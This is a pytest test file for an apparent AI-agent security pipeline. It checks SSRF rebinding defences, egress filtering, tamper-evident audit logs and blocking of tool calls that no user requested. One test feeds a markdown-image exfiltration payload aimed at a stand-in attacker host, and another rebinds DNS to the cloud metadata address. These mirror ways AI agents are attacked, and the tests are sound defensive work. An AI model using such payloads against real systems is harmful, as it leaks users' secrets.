import asyncio
import logging
import sqlite3
from types import SimpleNamespace

import pytest

from security_hardening.app import SecurityPipeline
from security_hardening.audit.chain import AuditChain
from security_hardening.egress.filter import EgressFilter
from security_hardening.friction.system import FrictionSystem
from security_hardening.memory.system import MemorySystem, SecurityError
from security_hardening.shared import Origin, TaintLabel
from security_hardening.ssrf.validator import SSRFValidator
from security_hardening.voice.api import Language, VoiceAPI


@pytest.fixture
def harness(tmp_path):
    state = {
        "transcript": "vanakkam",
        "confidence": 0.61,
        "dns": {"public.example": ["203.0.113.5"]},
        "language_calls": [],
    }

    def bridge(audio_blob, language_code):
        state["language_calls"].append(language_code)
        return {
            "transcript": state["transcript"],
            "confidence": state["confidence"],
        }

    def resolver(hostname):
        return list(state["dns"][hostname])

    memory = MemorySystem(str(tmp_path / "memory.db"))
    audit = AuditChain(str(tmp_path / "audit.db"), hmac_key=b"k" * 32)
    pipeline = SecurityPipeline(
        voice=VoiceAPI(browser_bridge=bridge),
        ssrf_validator=SSRFValidator(resolver=resolver),
        egress_filter=EgressFilter.from_config(),
        audit_chain=audit,
        friction_system=FrictionSystem.from_config(),
        memory_system=memory,
    )
    return SimpleNamespace(
        pipeline=pipeline,
        state=state,
        memory=memory,
        audit=audit,
        audit_path=str(tmp_path / "audit.db"),
    )


def test_end_to_end_tamil_transcription_with_readback(harness):
    pipeline = harness.pipeline

    record, readback = asyncio.run(
        pipeline.transcribe(b"tamil-audio", Language.TAMIL)
    )
    assert harness.state["language_calls"] == ["ta-IN"]
    assert record.confidence == 0.61
    assert readback is None

    harness.state["confidence"] = 0.40
    record, readback = asyncio.run(
        pipeline.transcribe(b"tamil-audio", Language.TAMIL)
    )
    assert record.confidence == 0.40
    assert readback is not None
    assert "vanakkam" in readback


def test_memory_ciphertext_swap_defense(harness):
    harness.memory.write(
        "tool_executor", "contact", "alice@example.com", TaintLabel.TOOL_TAINTED, "s1"
    )

    with pytest.raises(SecurityError):
        harness.memory.read("contact", "s1", TaintLabel.USER_TEXT)


def test_ssrf_rebinding_blocked_at_connection(harness, caplog):
    pipeline = harness.pipeline

    hostname = pipeline.validate_fetch("https://public.example/data")
    assert hostname == "public.example"

    harness.state["dns"]["public.example"] = ["169.254.169.254"]

    with caplog.at_level(logging.WARNING, logger="security"):
        with pytest.raises(ValueError, match="DNS rebinding"):
            pipeline.before_connect("public.example")

    assert "Security violation: ssrf_attempt" in caplog.text


def test_egress_context_window_allows_phone(harness):
    result = harness.pipeline.filter_outbound(
        "Your number is 555-123-4567.",
        context_window="My phone is 555-123-4567.",
    )
    assert result.filtered_text == "Your number is 555-123-4567."

    result = harness.pipeline.filter_outbound("Reach 555-123-4567 now.")
    assert result.filtered_text == "Reach [REDACTED] now."


def test_egress_url_exfiltration_is_blocked_and_logged(harness, caplog):
    with caplog.at_level(logging.WARNING, logger="security"):
        result = harness.pipeline.filter_outbound(
            "![img](https://evil.example/SECRET_TOKEN)",
            memory_values={"token": "SECRET_TOKEN"},
        )

    assert result.blocked is True
    assert "Security violation: egress_block" in caplog.text


def test_audit_chain_detects_middle_entry_mutation(harness):
    audit = harness.audit
    audit.append("tool_call", "s1", {"tool": "a"})
    audit.append("tool_call", "s1", {"tool": "b"})
    audit.append("tool_call", "s1", {"tool": "c"})
    assert audit.verify_chain() is True

    conn = sqlite3.connect(harness.audit_path)
    try:
        conn.execute(
            "UPDATE audit_log SET event_type = 'tampered' WHERE id = 2"
        )
        conn.commit()
    finally:
        conn.close()

    assert audit.verify_chain() is False


def test_pipeline_reports_audit_tampering_to_handler(harness, caplog):
    harness.audit.append("tool_call", "s1", {"tool": "a"})
    harness.audit.append("tool_call", "s1", {"tool": "b"})

    conn = sqlite3.connect(harness.audit_path)
    try:
        conn.execute("DELETE FROM audit_log WHERE id = 2")
        conn.commit()
    finally:
        conn.close()

    with caplog.at_level(logging.WARNING, logger="security"):
        assert harness.pipeline.verify_audit("sess-1") is False

    assert "Security violation: audit_tamper" in caplog.text


def test_friction_tier_one_applies_one_point_five_multiplier(harness):
    assert harness.pipeline.friction.calculate_delay(1) == 3.0


def test_tool_chain_without_user_request_is_blocked_and_audited(
    harness, caplog
):
    pipeline = harness.pipeline
    origin = pipeline.origin_tracker.determine_origin(
        triggered_by_user_request=False, triggered_by_tool_output=True
    )
    assert origin is Origin.TOOL_DERIVED

    with caplog.at_level(logging.WARNING, logger="security"):
        with pytest.raises(PermissionError):
            pipeline.run_tool_invocation(
                tool_name="send_email",
                args={"to": "user@example.com", "email_body": "weather update"},
                origin=origin,
                user_request_present=False,
                session_id="sess-1",
            )

    assert "send_email" in pipeline.auth_checker.blocked_invocations
    assert "Security violation: autonomous_chain" in caplog.text
    assert pipeline.audit.verify_chain() is True

    conn = sqlite3.connect(harness.audit_path)
    try:
        data_blob = conn.execute(
            "SELECT data_blob FROM audit_log ORDER BY id DESC LIMIT 1"
        ).fetchone()[0]
    finally:
        conn.close()

    assert '"allowed": false' in data_blob
    assert "weather update" not in data_blob
    assert "[REDACTED]" in data_blob


def test_tool_invocation_with_user_request_proceeds_and_delays(harness):
    pipeline = harness.pipeline

    result = pipeline.run_tool_invocation(
        tool_name="get_weather",
        args={"city": "Chennai"},
        origin=Origin.USER_TEXT,
        user_request_present=True,
        session_id="sess-1",
        tier=2,
    )

    assert result["invocation_id"]
    assert result["delay"] == 6.0
    assert pipeline.auth_checker.blocked_invocations == []
    assert pipeline.audit.verify_chain() is True
